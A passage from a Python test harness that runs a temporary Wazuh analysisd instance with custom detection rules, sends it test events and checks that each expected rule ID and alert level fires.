        for d in ("bin", "etc/rules", "etc/decoders", "etc/lists", "etc/shared", "etc/rootcheck", "queue/sockets", "queue/fts", "queue/db", "queue/alerts", "queue/diff", "queue/rids", "queue/tasks", "logs/alerts", "logs/archives", "logs/firewall", "stats", "var/run", "var/db", "tmp"): os.makedirs(h + "/" + d)
        shutil.copy(W + "/bin/wazuh-analysisd", h + "/bin/")
        for d in ("lib", "ruleset"): shutil.copytree(W + "/" + d, h + "/" + d, symlinks=True)
        for f in ("internal_options.conf", "localtime"):
            if os.path.exists(W + "/etc/" + f): shutil.copy(W + "/etc/" + f, h + "/etc/")
        shutil.copytree(W + "/etc/lists", h + "/etc/lists", dirs_exist_ok=True); open(h + "/etc/client.keys", "w").close(); open(h + "/etc/local_internal_options.conf", "w").close()
        for f in glob.glob(TOP + "/rules/*.xml") + glob.glob(TOP + "/rules-untested/*.xml"): shutil.copy(f, h + "/etc/rules/")
        for f in glob.glob(TOP + "/rules/decoders/*.xml"): shutil.copy(f, h + "/etc/decoders/")
        open(h + "/etc/ossec.conf", "w").write("""<ossec_config><global><jsonout_output>yes</jsonout_output><alerts_log>no</alerts_log><logall>no</logall></global><alerts><log_alert_level>1</log_alert_level></alerts>
<ruleset><decoder_dir>ruleset/decoders</decoder_dir><rule_dir>ruleset/rules</rule_dir><rule_exclude>0215-policy_rules.xml</rule_exclude><list>etc/lists/audit-keys</list><list>etc/lists/amazon/aws-eventnames</list><list>etc/lists/security-eventchannel</list>
%s<decoder_dir>etc/decoders</decoder_dir><rule_dir>etc/rules</rule_dir></ruleset></ossec_config>\n""" % "".join("<list>etc/lists/%s</list>" % os.path.relpath(f, h + "/etc/lists") for f in glob.glob(h + "/etc/lists/malicious-ioc/*") if not f.endswith(".cdb")))
        try: pwd.getpwnam("wazuh")
        except KeyError:                       # an unpacked package without an installed user: a user list only for this test
            for n, l in (("passwd", "wazuh:x:990:990::/:/bin/false\n"), ("group", "wazuh:x:990:\n")):
                open(t + "/" + n, "w").write(open("/etc/" + n).read() + l); subprocess.check_call(["mount", "--bind", t + "/" + n, "/etc/" + n])
        subprocess.check_call(["chown", "-R", "wazuh:wazuh", h])
        r = subprocess.run([h + "/bin/wazuh-analysisd", "-t"], cwd=h, capture_output=True, text=True)
        bad = [l for l in (r.stdout + r.stderr).splitlines() if any(w in l for w in ("WARNING", "ERROR", "CRITICAL")) and "resource limit" not in l]
        print("wazuh-analysisd -t: %s, %d warnings" % ("passed" if not r.returncode else "FAILED", len(bad)))
        if bad or r.returncode: print("\n".join(bad[:20])); return 1
        db = socket.socket(socket.AF_UNIX); db.bind(h + "/queue/db/wdb"); os.chmod(h + "/queue/db/wdb", 0o777); db.listen(64)   # stands in for the data base of agents

        def serve(c):
            while len(q := c.recv(4)) == 4:
                n = struct.unpack("<I", q)[0]
                while n > 0: n -= len(c.recv(n)) or n
                c.sendall(struct.pack("<I", 5) + b"ok []")

        def accept():
            while True: threading.Thread(target=serve, args=(db.accept()[0],), daemon=True).start()
        threading.Thread(target=accept, daemon=True).start()
        procs.append(subprocess.Popen([h + "/bin/wazuh-analysisd", "-f"], cwd=h, stdout=open(t + "/log", "w"), stderr=subprocess.STDOUT))
        q = h + "/queue/sockets/queue"
        for _ in range(120):
            if os.path.exists(q): break
            time.sleep(.5)
        else: print("analysisd did not start\n" + open(t + "/log").read()[-1500:]); return 1
        s = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM); time.sleep(1); s.connect(q)
        for i, (_, e, *_) in enumerate(T): s.send(e.replace("(", "(t%d_" % i, 1).encode()); time.sleep(.02)
        time.sleep(4); got = {}
        for l in open(h + "/logs/alerts/alerts.json"):
            o = json.loads(l); n = o["agent"]["name"]
            if n[0] == "t" and "_" in n: got[int(n[1:].split("_")[0])] = (int(o["rule"]["id"]), o["rule"]["level"])
        fail = 0
        for i, (name, _, want, *low) in enumerate(T):
            rid, lv = got.get(i, (0, 0)); block = (rid - 114400) // 20 if 114420 <= rid < 119900 else None
            ok = lv == low[0] and block in (want if isinstance(want, tuple) else (want,)) if low else lv < 7 if want is None else rid == want if isinstance(want, int) and want > 60000 else block in (want if isinstance(want, tuple) else (want,))
            fail += not ok; print("%-6s %-55s %s" % ("ok" if ok else "WRONG", name, "rule %d, level %d" % (rid, lv) if rid else "no alert"))
        print("%d of %d right" % (len(T) - fail, len(T))); return 1 if fail else 0
    finally:
        for p in procs: p.send_signal(signal.SIGKILL); p.wait()
        shutil.rmtree(t, ignore_errors=True)


if __name__ == "__main__": sys.exit(main())
